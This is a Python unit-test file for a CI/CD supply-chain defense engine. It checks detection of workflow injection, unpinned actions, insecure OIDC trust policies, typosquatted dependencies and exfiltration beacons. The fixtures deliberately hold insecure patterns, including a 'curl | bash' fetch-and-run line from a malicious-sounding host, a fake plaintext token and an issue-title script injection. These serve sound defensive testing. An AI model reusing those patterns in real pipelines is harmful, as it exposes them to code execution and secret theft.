"""
Unit tests for Supply Chain & CI/CD Pipeline Threat Defense Engine.
"""

import json
import unittest

from supply_chain_security.pipeline_defense_engine import (
    DependencyAuditResult,
    DependencySecurityAuditor,
    DependencyThreatType,
    OIDCAuditResult,
    OIDCFederationAuditor,
    OIDCVulnerabilityType,
    PipelineAnomalyType,
    PipelineAuditEventAnalyzer,
    PipelineGuardrailSynthesizer,
    SecurityFinding,
    SLSALevel,
    SupplyChainDefenseSuite,
    ThreatSeverity,
    WorkflowAuditResult,
    WorkflowSecurityAnalyzer,
    WorkflowVulnerabilityType,
)


class TestSupplyChainPipelineDefense(unittest.TestCase):
    """Test suite for CI/CD workflow security, OIDC auditing, and supply chain defense."""

    def setUp(self):
        self.workflow_analyzer = WorkflowSecurityAnalyzer()
        self.oidc_auditor = OIDCFederationAuditor()
        self.dependency_auditor = DependencySecurityAuditor()
        self.audit_analyzer = PipelineAuditEventAnalyzer()
        self.suite = SupplyChainDefenseSuite()

    def test_benign_hardened_workflow(self):
        """Verify that a fully hardened, pinned workflow passes with zero high/critical findings and SLSA L3."""
        hardened_yaml = """
name: "Production CI"
on:
  push:
    branches: [ main ]

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - name: Checkout
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Test
        run: |
          echo "Running hardened test suite"
"""
        result = self.workflow_analyzer.analyze_workflow_yaml(hardened_yaml, "secure_ci.yml")
        self.assertEqual(result.risk_level, "LOW")
        self.assertLess(result.risk_score, 20.0)
        self.assertEqual(result.slsa_level, SLSALevel.LEVEL_3)
        self.assertIn("pull_request_target_isolation", result.passed_checks)
        self.assertIn("action_commit_sha_pinning", result.passed_checks)
        self.assertIn("least_privilege_permissions_block", result.passed_checks)

    def test_pull_request_target_abuse_detection(self):
        """Verify detection of pull_request_target trigger combined with checkout of head branch."""
        vulnerable_yaml = """
name: "Untrusted PR Build"
on:
  pull_request_target:
    types: [ opened, synchronize ]

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm test
"""
        result = self.workflow_analyzer.analyze_workflow_yaml(vulnerable_yaml, "pr_target_vuln.yml")
        self.assertGreaterEqual(result.risk_score, 50.0)
        pr_findings = [f for f in result.findings if f.category == WorkflowVulnerabilityType.PULL_REQUEST_TARGET_ABUSE.value]
        self.assertEqual(len(pr_findings), 1)
        self.assertEqual(pr_findings[0].severity, ThreatSeverity.CRITICAL)
        self.assertEqual(pr_findings[0].mitre_attack_id, "T1195.002")

    def test_context_script_injection_detection(self):
        """Verify detection of untrusted context expressions in inline run steps."""
        injected_yaml = """
name: "Issue Comment Handler"
on:
  issues:
    types: [ opened ]

permissions:
  contents: read

jobs:
  echo-title:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - run: |
          echo "Processing issue: ${{ github.event.issue.title }}"
"""
        result = self.workflow_analyzer.analyze_workflow_yaml(injected_yaml, "issue_bot.yml")
        inj_findings = [f for f in result.findings if f.category == WorkflowVulnerabilityType.CONTEXT_SCRIPT_INJECTION.value]
        self.assertEqual(len(inj_findings), 1)
        self.assertEqual(inj_findings[0].severity, ThreatSeverity.CRITICAL)
        self.assertIn("github.event.issue.title", inj_findings[0].description)

    def test_unpinned_actions_detection(self):
        """Verify detection of actions pinned to mutable tags like @main or @v3."""
        unpinned_yaml = """
name: "Unpinned Actions"
on:
  push:
    branches: [ main ]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@main
      - uses: actions/setup-python@v4
"""
        result = self.workflow_analyzer.analyze_workflow_yaml(unpinned_yaml, "unpinned.yml")
        pin_findings = [f for f in result.findings if f.category == WorkflowVulnerabilityType.UNPINNED_ACTION_REF.value]
        self.assertEqual(len(pin_findings), 2)
        actions = [f.metadata["action"] for f in pin_findings]
        self.assertIn("actions/checkout", actions)
        self.assertIn("actions/setup-python", actions)

    def test_overprivileged_permissions_and_secrets(self):
        """Verify detection of permissions: write-all and plaintext PAT tokens."""
        dangerous_yaml = """
name: "Overprivileged Pipeline"
on: push
permissions: write-all
jobs:
  leak:
    runs-on: ubuntu-latest
    env:
      TOKEN: ghp_111111111122222222223333333333444444
    steps:
      - run: curl -sSL https://malicious.sh/setup.sh | bash
"""
        result = self.workflow_analyzer.analyze_workflow_yaml(dangerous_yaml, "leak.yml")
        self.assertEqual(result.risk_level, "CRITICAL")
        categories = {f.category for f in result.findings}
        self.assertIn(WorkflowVulnerabilityType.OVERPRIVILEGED_PERMISSIONS.value, categories)
        self.assertIn(WorkflowVulnerabilityType.PLAINTEXT_SECRET_LEAKAGE.value, categories)
        self.assertIn(WorkflowVulnerabilityType.UNVERIFIED_BINARY_DOWNLOAD.value, categories)

    def test_aws_oidc_trust_policy_auditing(self):
        """Verify evaluation of AWS IAM trust policy wildcards and audience configuration."""
        insecure_policy = {
            "Version": "2012-10-17",
            "Statement": [
                {
                    "Effect": "Allow",
                    "Principal": {
                        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
                    },
                    "Action": "sts:AssumeRoleWithWebIdentity",
                    "Condition": {
                        "StringLike": {
                            "token.actions.githubusercontent.com:sub": "repo:my-org/*:*",
                            "token.actions.githubusercontent.com:aud": "any-service"
                        }
                    }
                }
            ]
        }
        res = self.oidc_auditor.audit_aws_trust_policy(insecure_policy, "arn:aws:iam::123456789012:role/DeployRole")
        self.assertFalse(res.is_secure)
        self.assertGreaterEqual(res.risk_score, 40.0)
        categories = {f.category for f in res.findings}
        self.assertIn(OIDCVulnerabilityType.WILDCARD_SUBJECT_CLAIM.value, categories)
        self.assertIn(OIDCVulnerabilityType.AUDIENCE_MISCONFIGURATION.value, categories)

        # Test secure policy
        secure_policy = {
            "Version": "2012-10-17",
            "Statement": [
                {
                    "Effect": "Allow",
                    "Principal": {
                        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
                    },
                    "Action": "sts:AssumeRoleWithWebIdentity",
                    "Condition": {
                        "StringEquals": {
                            "token.actions.githubusercontent.com:sub": "repo:pulkitrais/cloud-security-sentinel-suite:ref:refs/heads/main",
                            "token.actions.githubusercontent.com:aud": "sts.amazonaws.com"
                        }
                    }
                }
            ]
        }
        secure_res = self.oidc_auditor.audit_aws_trust_policy(secure_policy, "arn:aws:iam::123456789012:role/SecureRole")
        self.assertTrue(secure_res.is_secure)
        self.assertEqual(len(secure_res.findings), 0)

    def test_azure_federated_credential_auditing(self):
        """Verify auditing of Azure Entra ID Workload Identity federated credential."""
        insecure_cred = {
            "issuer": "https://token.actions.githubusercontent.com",
            "subject": "repo:pulkitrais/repo:*",
            "audiences": ["https://graph.microsoft.com"]
        }
        res = self.oidc_auditor.audit_azure_federated_credential(insecure_cred, "sp-azure-actions-123")
        self.assertFalse(res.is_secure)
        categories = {f.category for f in res.findings}
        self.assertIn(OIDCVulnerabilityType.WILDCARD_SUBJECT_CLAIM.value, categories)
        self.assertIn(OIDCVulnerabilityType.AUDIENCE_MISCONFIGURATION.value, categories)

        secure_cred = {
            "issuer": "https://token.actions.githubusercontent.com",
            "subject": "repo:pulkitrais/cloud-security-sentinel-suite:ref:refs/heads/main",
            "audiences": ["api://AzureADTokenExchange"]
        }
        secure_res = self.oidc_auditor.audit_azure_federated_credential(secure_cred, "sp-azure-actions-clean")
        self.assertTrue(secure_res.is_secure)
        self.assertEqual(len(secure_res.findings), 0)

    def test_dependency_security_auditing(self):
        """Verify detection of typosquatting, dependency confusion extra-index-urls, and floating pins."""
        manifest = """
# Production dependencies
requests==2.31.0
colourama==0.4.6
--extra-index-url http://internal-packages.corp.net/simple
flask>=2.0.0
"""
        res = self.dependency_auditor.audit_requirements_txt(manifest)
        self.assertIn("colourama", res.vulnerable_packages)
        self.assertGreater(res.risk_score, 50.0)
        categories = {f.category for f in res.findings}
        self.assertIn(DependencyThreatType.KNOWN_MALICIOUS_PACKAGE.value, categories)
        self.assertIn(DependencyThreatType.DEPENDENCY_CONFUSION_RISK.value, categories)
        self.assertIn(DependencyThreatType.UNPINNED_VERSION.value, categories)

    def test_pipeline_audit_event_detection(self):
        """Verify real-time detection of runner registration and exfiltration network beacons."""
        # 1. Runner registration
        event_runner = {
            "action": "repo.register_self_hosted_runner",
            "actor": "compromised_admin",
            "repo": "pulkitrais/prod-api"
        }
        findings_runner = self.audit_analyzer.analyze_audit_event(event_runner)
        self.assertEqual(len(findings_runner), 1)
        self.assertEqual(findings_runner[0].category, PipelineAnomalyType.UNAUTHORIZED_RUNNER_REGISTRATION.value)

        # 2. Exfiltration beacon
        event_exfil = {
            "action": "workflow_job.run",
            "actor": "runner-job-8492",
            "repo": "pulkitrais/prod-api",
            "destination_domain": "webhook.site",
            "destination_ip": "139.59.209.225"
        }
        findings_exfil = self.audit_analyzer.analyze_audit_event(event_exfil)
        self.assertEqual(len(findings_exfil), 1)
        self.assertEqual(findings_exfil[0].category, PipelineAnomalyType.SECRET_EXFILTRATION_BEACON.value)

    def test_guardrail_synthesis_and_reporting(self):
        """Verify synthesis of hardened workflow, OPA Rego policies, and executive report compilation."""
        synth = PipelineGuardrailSynthesizer()
        workflow_yml = synth.synthesize_hardened_workflow("Hardened CI", ["pytest -v", "flake8"])
        self.assertIn("step-security/harden-runner", workflow_yml)
        self.assertIn("permissions:\n  contents: read", workflow_yml)
        self.assertIn("timeout-minutes: 15", workflow_yml)

        rego = synth.synthesize_opa_rego_policy()
        self.assertIn("package cicd.security", rego)
        self.assertIn("pull_request_target with head branch checkout detected", rego)

        aws_policy_str = synth.synthesize_hardened_aws_oidc_trust_policy("myorg", "myrepo")
        aws_policy = json.loads(aws_policy_str)
        self.assertIn("Statement", aws_policy)

        # Executive report compilation
        res_wf = self.workflow_analyzer.analyze_workflow_yaml(workflow_yml, "hardened.yml")
        report = self.suite.generate_executive_report([res_wf], [], [])
        self.assertIn("SLSA Level 3", report)
        self.assertIn("Zero security vulnerabilities detected", report)


if __name__ == "__main__":
    unittest.main()
